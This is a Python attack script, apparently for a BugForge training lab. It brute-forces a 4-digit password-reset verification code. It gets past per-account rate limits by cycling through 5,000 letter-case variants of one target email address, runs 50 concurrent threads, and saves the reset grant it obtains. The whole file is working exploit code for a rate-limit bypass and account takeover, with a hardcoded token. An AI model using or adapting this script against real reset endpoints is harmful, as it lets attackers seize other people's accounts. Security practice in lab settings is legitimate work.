# script by deepseek and z.ai
import concurrent.futures
import json
import threading
import urllib.error
import urllib.parse
import urllib.request

LAB_HOST = "https://lab-1796370430324-1547jw.labs-app.bugforge.io/"
TOKEN = "9a6fed3a14d8b6f40f5daac31806ed19"
BASE_EMAIL = "escalations@relaybox.app"

# Variants already used while testing. Skip them to avoid a partly-used counter.
EXCLUDE = {
    BASE_EMAIL.lower(),
    "Escalations@relaybox.app",
}

local, domain = BASE_EMAIL.split("@")
local_letters = [(i, c) for i, c in enumerate(local) if c.isalpha()]
domain_letters = [(i, c) for i, c in enumerate(domain) if c.isalpha()]


def variant(n):
    local_chars = list(local)
    domain_chars = list(domain)

    for k, (i, c) in enumerate(local_letters):
        local_chars[i] = c.upper() if (n >> k) & 1 else c.lower()

    for k, (i, c) in enumerate(domain_letters):
        bit = k + len(local_letters)
        domain_chars[i] = c.upper() if (n >> bit) & 1 else c.lower()

    return "".join(local_chars) + "@" + "".join(domain_chars)


variants = []
seen = set()
n = 1
while len(variants) < 5000:
    v = variant(n)
    if v not in EXCLUDE and v not in seen:
        seen.add(v)
        variants.append(v)
    n += 1

codes = [f"{i:04d}" for i in range(10000)]
jobs = [
    (variants[i], codes[2 * i], codes[2 * i + 1])
    for i in range(5000)
]

stop = threading.Event()
lock = threading.Lock()
counts = {"incorrect": 0, "locked": 0, "other": 0, "error": 0}


# CHANGED: also return the response headers so they can be shown on a hit.
def attempt(email, code):
    body = urllib.parse.urlencode({
        "token": TOKEN,
        "email": email,
        "code": code,
    }).encode()
    req = urllib.request.Request(
        LAB_HOST + "/auth/reset/verify",
        data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=25) as resp:
            return resp.status, dict(resp.headers.items()), resp.read().decode()
    except urllib.error.HTTPError as exc:
        # exc.headers is available on HTTPError responses too.
        return exc.code, dict(exc.headers.items()), exc.read().decode()
    except Exception as exc:
        return "ERR", {}, str(exc)


# CHANGED: central place to report and record the hit, including headers.
def report_found(email, code, status, headers, body):
    lines = []
    lines.append("=" * 60)
    lines.append("FOUND — stopping all further attempts")
    lines.append(f"email  = {email}")
    lines.append(f"code   = {code}")
    lines.append(f"status = {status}")
    lines.append("response headers:")
    for k, v in headers.items():
        lines.append(f"  {k}: {v}")
    lines.append(f"body   = {body[:500]}")
    lines.append("=" * 60)
    report = "\n".join(lines)

    print(report, flush=True)

    # Keep the grant + full context (email, code, headers) on disk.
    with open("grant.txt", "w") as fh:
        fh.write(report + "\n")


def worker(job):
    if stop.is_set():
        return

    email, code1, code2 = job

    for code in (code1, code2):
        if stop.is_set():
            return

        status, headers, body = attempt(email, code)

        # CHANGED: if another thread already found the code while this request
        # was in flight, drop the result silently. This is what caused the
        # misleading "INTERESTING ... invalid or has expired" spam after FOUND:
        # the successful verification consumed the reset request, so every
        # in-flight attempt came back as 400 expired.
        if stop.is_set():
            return

        with lock:
            if status == 400 and "Incorrect device code" in body:
                counts["incorrect"] += 1
            elif status == 429:
                counts["locked"] += 1
            elif status == "ERR":
                counts["error"] += 1
            else:
                counts["other"] += 1

                # Success looks like:
                # 200 {"ok":true,"grant":"..."}
                try:
                    grant = json.loads(body).get("grant")
                except Exception:
                    grant = None

                if grant:
                    report_found(email, code, status, headers, body)
                    stop.set()
                    return

                # Only reached when no hit has been found yet, so these are
                # genuinely interesting (e.g. 400 "invalid or expired" before
                # the code is found, non-JSON 200s, etc.).
                print(
                    f"INTERESTING status={status} code={code} email={email} "
                    f"body={body[:300]}",
                    flush=True,
                )


if __name__ == "__main__":
    # CHANGED: submit jobs individually so pending (not-yet-started) jobs can
    # be cancelled the moment the code is found, instead of letting the pool
    # churn through the full 10k attempts.
    with concurrent.futures.ThreadPoolExecutor(max_workers=50) as pool:
        futures = [pool.submit(worker, job) for job in jobs]
        # Wait for completion, but bail out early as soon as stop is set.
        done, not_done = concurrent.futures.wait(
            futures,
            return_when=concurrent.futures.FIRST_COMPLETED,
        )
        if stop.is_set():
            # Cancel everything that hasn't started running yet.
            pool.shutdown(wait=False, cancel_futures=True)
        else:
            pool.shutdown(wait=True)

    print(counts)
    print("stopped: grant found" if stop.is_set() else "no grant found")
